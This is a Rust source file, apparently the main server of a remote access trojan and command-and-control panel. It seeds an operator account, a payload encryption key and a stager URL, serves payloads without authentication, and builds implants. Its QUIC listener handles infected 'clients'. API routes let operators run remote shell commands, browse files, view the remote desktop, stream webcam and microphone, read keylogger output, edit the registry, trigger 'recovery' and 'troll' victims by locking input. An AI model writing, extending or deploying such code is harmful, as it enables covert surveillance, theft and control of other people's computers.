use anyhow::Result;
use axum::{
    routing::{delete, get, post},
    Router,
};
use std::sync::Arc;
use tower_http::cors::CorsLayer;

pub mod auth;
mod c2;
mod db;
mod error;
pub mod plugins;
mod routes;
mod state;
use auth::hash_password;
use sqlx::sqlite::{SqlitePoolOptions, SqliteConnectOptions, SqliteJournalMode, SqliteSynchronous};
use std::str::FromStr;
use std::time::Duration;
use state::AppState;

#[tokio::main]
async fn main() -> Result<()> {
    rustls::crypto::ring::default_provider()
        .install_default()
        .expect("Failed to install rustls crypto provider");

    tracing_subscriber::fmt()
        .with_env_filter(
            tracing_subscriber::EnvFilter::try_from_default_env()
                .unwrap_or_else(|_| tracing_subscriber::EnvFilter::new("info")),
        )
        .init();
    tracing::info!("Starting Core Server...");

    let connection_options = SqliteConnectOptions::from_str("sqlite://cumster.db?mode=rwc")?
        .journal_mode(SqliteJournalMode::Wal)
        .synchronous(SqliteSynchronous::Normal)
        .foreign_keys(true)
        .busy_timeout(Duration::from_secs(5));

    let db = SqlitePoolOptions::new()
        .max_connections(5)
        .connect_with(connection_options)
        .await?;

    // Run versioned migrations from the migrations/ directory
    sqlx::migrate!()
        .run(&db)
        .await?;
    tracing::info!("Database migrations applied successfully");

    // Seed default operator if no operators exist
    {
        use sqlx::Row;
        let count: i64 = sqlx::query("SELECT COUNT(*) as cnt FROM operators")
            .fetch_one(&db)
            .await?
            .get("cnt");
        if count == 0 {
            // Generate a secure random password instead of using a hardcoded default
            let default_password = uuid::Uuid::new_v4().to_string().replace("-", "");
            let default_password = &default_password[..16]; // Take first 16 chars
            let default_hash = hash_password(default_password);
            sqlx::query("INSERT INTO operators (username, password_hash, role) VALUES (?, ?, ?)")
                .bind("admin")
                .bind(&default_hash)
                .bind("admin")
                .execute(&db)
                .await?;
            tracing::warn!("══════════════════════════════════════════════════");
            tracing::warn!("  DEFAULT OPERATOR CREATED");
            tracing::warn!("  Username: admin");
            tracing::warn!("  Password: {}", default_password);
            tracing::warn!("  CHANGE THIS PASSWORD IMMEDIATELY!");
            tracing::warn!("══════════════════════════════════════════════════");
        }
    }

    // Seed default settings if none exist
    {
        use sqlx::Row;
        let count: i64 = sqlx::query("SELECT COUNT(*) as cnt FROM settings")
            .fetch_one(&db)
            .await?
            .get("cnt");
        if count == 0 {
            // Generate a random payload encryption key for this deployment
            let random_payload_key = {
                let key_uuid1 = uuid::Uuid::new_v4();
                let key_uuid2 = uuid::Uuid::new_v4();
                let combined = format!("{}{}", key_uuid1.as_simple(), key_uuid2.as_simple());
                combined[..64].to_string() // 64 hex chars = 32 bytes
            };

            for (k, v) in [
                ("theme", "midnight"),
                ("animations", "true"),
                ("quic_port", "4433"),
                ("two_factor", "false"),
                ("notifications", "true"),
                ("payload_key", random_payload_key.as_str()),
                ("stager_url", "http://127.0.0.1:8081/api/payload"),
            ] {
                sqlx::query("INSERT INTO settings (key, value) VALUES (?, ?)")
                    .bind(k)
                    .bind(v)
                    .execute(&db)
                    .await?;
            }
            tracing::info!("Seeded default settings");
        }
    }

    // Migrate existing clients' usernames into the persistent hwid_usernames table
    if let Ok(clients) = sqlx::query("SELECT hwid, info_json FROM clients")
        .fetch_all(&db)
        .await
    {
        for row in clients {
            use sqlx::Row;
            let hwid: String = row.get("hwid");
            let info_json: String = row.get("info_json");
            if let Ok(info) = serde_json::from_str::<shared::models::client::ClientInfo>(&info_json) {
                let _ = sqlx::query("INSERT OR IGNORE INTO hwid_usernames (hwid, username) VALUES (?, ?)")
                    .bind(&hwid)
                    .bind(&info.username)
                    .execute(&db)
                    .await;
            }
        }
    }

    // Initialize Plugin Registry
    let plugin_registry = Arc::new(plugins::PluginRegistry::new());
    plugin_registry.register(Arc::new(template_skill_server::TemplateServerPlugin::new()));

    let initial_port: String = {
        use sqlx::Row;
        sqlx::query("SELECT value FROM settings WHERE key = 'quic_port'")
            .fetch_one(&db)
            .await.map_or_else(|_| "4433".to_string(), |row| row.get("value"))
    };
    let initial_bind_addr: std::net::SocketAddr = format!("0.0.0.0:{initial_port}")
        .parse()
        .unwrap_or_else(|_| "0.0.0.0:4433".parse().unwrap());

    let (quic_addr_tx, mut quic_addr_rx) = tokio::sync::watch::channel(initial_bind_addr);

    // Initialize MaxMind GeoIP Offline DBs
    tokio::fs::create_dir_all("data").await.unwrap_or_default();
    
    let city_db_path = "data/GeoLite2-City.mmdb";
    if !tokio::fs::try_exists(city_db_path).await.unwrap_or(false) {
        tracing::info!("Downloading offline GeoLite2-City database...");
        if let Ok(resp) = reqwest::get("https://raw.githubusercontent.com/P3TERX/GeoLite.mmdb/download/GeoLite2-City.mmdb").await {
            if let Ok(bytes) = resp.bytes().await {
                let _ = tokio::fs::write(city_db_path, bytes).await;
                tracing::info!("GeoLite2-City database downloaded!");
            }
        }
    }
    
    let asn_db_path = "data/GeoLite2-ASN.mmdb";
    if !tokio::fs::try_exists(asn_db_path).await.unwrap_or(false) {
        tracing::info!("Downloading offline GeoLite2-ASN database...");
        if let Ok(resp) = reqwest::get("https://raw.githubusercontent.com/P3TERX/GeoLite.mmdb/download/GeoLite2-ASN.mmdb").await {
            if let Ok(bytes) = resp.bytes().await {
                let _ = tokio::fs::write(asn_db_path, bytes).await;
                tracing::info!("GeoLite2-ASN database downloaded!");
            }
        }
    }

    let geoip_city = Arc::new(maxminddb::Reader::open_readfile(city_db_path).ok());
    let geoip_asn = Arc::new(maxminddb::Reader::open_readfile(asn_db_path).ok());

    let state = AppState {
        db,
        plugin_registry,
        frame_relays: Arc::new(dashmap::DashMap::new()),
        input_relays: Arc::new(dashmap::DashMap::new()),
        audio_relays: Arc::new(dashmap::DashMap::new()),
        webcam_relays: Arc::new(dashmap::DashMap::new()),
        chat_relays: Arc::new(dashmap::DashMap::new()),
        keylogger_relays: Arc::new(dashmap::DashMap::new()),
        operator_sessions: Arc::new(dashmap::DashMap::new()),
        active_clients: Arc::new(dashmap::DashMap::new()),
        geoip_city,
        geoip_asn,
        quic_addr_tx: Arc::new(quic_addr_tx),
        window_watcher_rules_cache: Arc::new(dashmap::DashMap::new()),
        window_watcher_alerts_cache: Arc::new(dashmap::DashMap::new()),
    };

    let active_clients_cache = state.active_clients.clone();
    let window_watcher_alerts_cache = state.window_watcher_alerts_cache.clone();
    let session_cleanup_db = state.db.clone();
    let session_cleanup_cache = state.operator_sessions.clone();
    tokio::spawn(async move {
        loop {
            tokio::time::sleep(std::time::Duration::from_secs(60)).await;
            let now = std::time::Instant::now();
            // Retain only recently active clients in memory (seen in last 5 minutes)
            active_clients_cache.retain(|_, last_seen| now.duration_since(*last_seen).as_secs() < 300);

            // Prune alerts older than 5 minutes to keep memory footprint minimal
            window_watcher_alerts_cache.retain(|_, last_matched| last_matched.elapsed().as_secs() < 300);

            // Prune expired operator sessions (older than 24 hours)
            let expired_tokens: Vec<String> = {
                let rows = sqlx::query(
                    "DELETE FROM operator_sessions WHERE created_at < datetime('now', '-24 hours') RETURNING token"
                )
                .fetch_all(&session_cleanup_db)
                .await;
                
                if let Ok(rows) = rows {
                    use sqlx::Row;
                    rows.iter().map(|r| r.get::<String, _>("token")).collect()
                } else {
                    Vec::new()
                }
            };
            for token in &expired_tokens {
                session_cleanup_cache.remove(token);
            }
            if !expired_tokens.is_empty() {
                tracing::info!("Pruned {} expired operator sessions", expired_tokens.len());
            }
        }
    });


    let api_state = state.clone();
    tokio::spawn(async move {
        let app = Router::new()
            // Public (no auth)
            .route("/api/auth/login", post(routes::auth::login))
            .route("/api/payload", get(routes::payload::serve_payload))
            // Protected (require Bearer token)
            .route("/api/auth/me", get(routes::auth::auth_me))
            .route("/api/auth/logout", post(routes::auth::logout))
            .route("/api/clients", get(routes::clients::list_clients))
            .route("/api/clients/:hwid", delete(routes::clients::delete_client))
            .route(
                "/api/clients/:hwid/notes",
                get(routes::clients::get_client_note).post(routes::clients::update_client_note),
            )
            .route(
                "/api/clients/:hwid/group",
                post(routes::clients::update_client_group),
            )
            .route(
                "/api/clients/:hwid/execute",
                post(routes::shell::execute_command),
            )
            .route(
                "/api/clients/:hwid/execute/stream",
                post(routes::shell::execute_stream_command),
            )
            .route(
                "/api/clients/:hwid/execute/stream/input",
                post(routes::shell::stream_input_command),
            )
            .route(
                "/api/clients/:hwid/files",
                post(routes::files::file_operation),
            )
            .route(
                "/api/clients/:hwid/remote-desktop",
                post(routes::remotedesktop::remote_desktop_action),
            )
            .route(
                "/api/clients/:hwid/remote-desktop/ws",
                get(routes::remotedesktop::rd_frame_ws),
            )
            .route(
                "/api/clients/:hwid/avnc",
                post(routes::avnc::avnc_action),
            )
            .route(
                "/api/clients/:hwid/avnc/ws",
                get(routes::avnc::avnc_frame_ws),
            )
            .route(
                "/api/clients/:hwid/taskmanager",
                post(routes::taskmanager::taskmanager_action),
            )
            .route(
                "/api/clients/:hwid/registry",
                post(routes::registry::registry_action),
            )
            .route(
                "/api/clients/:hwid/clipboard",
                post(routes::clipboard::clipboard_action),
            )
            .route(
                "/api/clients/:hwid/audio",
                post(routes::audio::audio_action),
            )
            .route("/api/clients/:hwid/audio/ws", get(routes::audio::audio_ws))
            .route(
                "/api/clients/:hwid/webcam",
                post(routes::webcam::webcam_action),
            )
            .route(
                "/api/clients/:hwid/webcam/ws",
                get(routes::webcam::webcam_ws),
            )
            .route(
                "/api/clients/:hwid/chat",
                post(routes::chat::chat_action),
            )
            .route(
                "/api/clients/:hwid/chat/ws",
                get(routes::chat::chat_ws),
            )
            .route(
                "/api/clients/:hwid/keylogger",
                post(routes::keylogger::keylogger_action),
            )
            .route(
                "/api/clients/:hwid/keylogger/ws",
                get(routes::keylogger::keylogger_ws),
            )
            .route(
                "/api/clients/:hwid/openurl",
                post(routes::misc::open_url),
            )
            .route(
                "/api/clients/:hwid/env",
                post(routes::env::env_action),
            )
            .route(
                "/api/clients/:hwid/recovery",
                post(routes::recovery::trigger_recovery),
            )
            .route(
                "/api/clients/:hwid/network-bench",
                post(routes::network_bench::start_network_bench),
            )
            .route(
                "/api/clients/:hwid/window-watcher/rules",

                get(routes::window_watcher::list_rules).post(routes::window_watcher::add_rule),
            )
            .route(
                "/api/clients/:hwid/window-watcher/rules/:rule_id",
                delete(routes::window_watcher::delete_rule),
            )
            .route(
                "/api/clients/:hwid/trolling/overlay",
                post(routes::trolling::set_overlay),
            )
            .route(
                "/api/clients/:hwid/trolling/rotation",
                post(routes::trolling::set_rotation),
            )
            .route(
                "/api/clients/:hwid/trolling/taskbar",
                post(routes::trolling::set_taskbar),
            )
            .route(
                "/api/clients/:hwid/trolling/desktop",
                post(routes::trolling::set_desktop),
            )
            .route(
                "/api/clients/:hwid/trolling/input",
                post(routes::trolling::set_input_lock),
            )
            .route(
                "/api/clients/:hwid/trolling/loop",
                post(routes::trolling::set_loop),
            )
            .route(
                "/api/clients/:hwid/trolling/volume",
                post(routes::trolling::set_volume),
            )
            .route(
                "/api/clients/:hwid/trolling/mic",
                post(routes::trolling::set_mic),
            )
            .route(
                "/api/clients/:hwid/trolling/wallpaper",
                post(routes::trolling::set_wallpaper),
            )
            .route(
                "/api/clients/:hwid/trolling/tts",
                post(routes::trolling::tts_speak),
            )
            .route(
                "/api/clients/:hwid/window-watcher/alerts",
                get(routes::window_watcher::list_alerts),
            )
            .route(
                "/api/clients/:hwid/window-watcher/alerts/:alert_id",
                delete(routes::window_watcher::delete_alert),
            )

            .route(
                "/api/clients/:hwid/results",
                get(routes::results::get_results),
            )
            .route(
                "/api/dashboard/stats",
                get(routes::dashboard::dashboard_stats),
            )
            .route(
                "/api/settings",
                get(routes::settings::get_settings).put(routes::settings::update_settings),
            )
            .route(
                "/api/settings/restart-listener",
                post(routes::settings::restart_listener),
            )
            .route(
                "/api/builds",
                get(routes::builds::list_builds).post(routes::builds::create_build),
            )
            .route(
                "/api/builds/trigger",
                post(routes::builds::trigger_build),
            )
            .route(
                "/api/builds/status/:id",
                get(routes::builds::get_build_status),
            )
            .route(
                "/api/builds/download/:filename",
                get(routes::builds::download_build),
            )
            .route(
                "/assets/flags/:filename",
                get(serve_flag),
            )
            .route(
                "/assets/os/:filename",
                get(serve_os_icon),
            )
            .layer(CorsLayer::permissive())
            .with_state(api_state);

        let listener = tokio::net::TcpListener::bind("0.0.0.0:8081")
            .await
            .unwrap();
        tracing::info!("HTTP API listening on 0.0.0.0:8081 (All Interfaces)");
        axum::serve(listener, app).await.unwrap();
    });

    // Run the QUIC server listener in a cancellable loop
    loop {
        let current_addr = *quic_addr_rx.borrow();

        let endpoint = match shared::network::create_server_endpoint(current_addr) {
            Ok(ep) => {
                tracing::info!("QUIC Server listening on {}", current_addr);
                ep
            }
            Err(e) => {
                tracing::error!("Failed to create QUIC server endpoint on {}: {}", current_addr, e);
                // If it fails to bind, wait until watch channel receives a new address, or wait 5s
                tokio::select! {
                    res = quic_addr_rx.changed() => {
                        if res.is_ok() {
                            tracing::info!("Received new QUIC address update, retrying bind...");
                        }
                    }
                    () = tokio::time::sleep(std::time::Duration::from_secs(5)) => {}
                }
                continue;
            }
        };

        let mut restart_triggered = false;
        loop {
            tokio::select! {
                incoming = endpoint.accept() => {
                    if let Some(incoming) = incoming {
                        let state_clone = state.clone();
                        tokio::spawn(async move {
                            match incoming.await {
                                Ok(connection) => {
                                    tracing::debug!("Client connected from {}", connection.remote_address());
                                    if let Err(e) = c2::handle_client(connection, state_clone).await {
                                        tracing::error!("Client handling error: {}", e);
                                    }
                                }
                                Err(e) => tracing::error!("Connection failed: {}", e),
                            }
                        });
                    } else {
                        break;
                    }
                }
                res = quic_addr_rx.changed() => {
                    if res.is_ok() {
                        tracing::info!("QUIC Listener restart requested. Tearing down endpoint on {}...", current_addr);
                        restart_triggered = true;
                        break;
                    }
                }
            }
        }

        if restart_triggered {
            endpoint.close(0u32.into(), b"Restarting");
            tokio::time::sleep(std::time::Duration::from_millis(500)).await;
        }
    }
}

async fn serve_flag(
    axum::extract::Path(filename): axum::extract::Path<String>,
) -> impl axum::response::IntoResponse {
    use axum::response::IntoResponse;
    if filename.contains("..") || filename.contains('/') || filename.contains('\\') {
        return (axum::http::StatusCode::BAD_REQUEST, "Invalid filename").into_response();
    }
    let path = std::path::Path::new("server/packages/ui/assets/flags").join(&filename);
    match tokio::fs::read(&path).await {
        Ok(bytes) => {
            let content_type = if filename.ends_with(".png") {
                "image/png"
            } else if filename.ends_with(".ico") {
                "image/x-icon"
            } else {
                "application/octet-stream"
            };
            
            axum::response::Response::builder()
                .header(axum::http::header::CONTENT_TYPE, content_type)
                .body(axum::body::Body::from(bytes))
                .unwrap_or_else(|_| (axum::http::StatusCode::INTERNAL_SERVER_ERROR, "Internal Error").into_response())
        }
        Err(_) => (axum::http::StatusCode::NOT_FOUND, "Not Found").into_response()
    }
}

async fn serve_os_icon(
    axum::extract::Path(filename): axum::extract::Path<String>,
) -> impl axum::response::IntoResponse {
    use axum::response::IntoResponse;
    if filename.contains("..") || filename.contains('/') || filename.contains('\\') {
        return (axum::http::StatusCode::BAD_REQUEST, "Invalid filename").into_response();
    }
    let path = std::path::Path::new("server/packages/ui/assets/os").join(&filename);
    match tokio::fs::read(&path).await {
        Ok(bytes) => {
            let content_type = if filename.ends_with(".png") {
                "image/png"
            } else {
                "application/octet-stream"
            };
            
            axum::response::Response::builder()
                .header(axum::http::header::CONTENT_TYPE, content_type)
                .body(axum::body::Body::from(bytes))
                .unwrap_or_else(|_| (axum::http::StatusCode::INTERNAL_SERVER_ERROR, "Internal Error").into_response())
        }
        Err(_) => (axum::http::StatusCode::NOT_FOUND, "Not Found").into_response()
    }
}
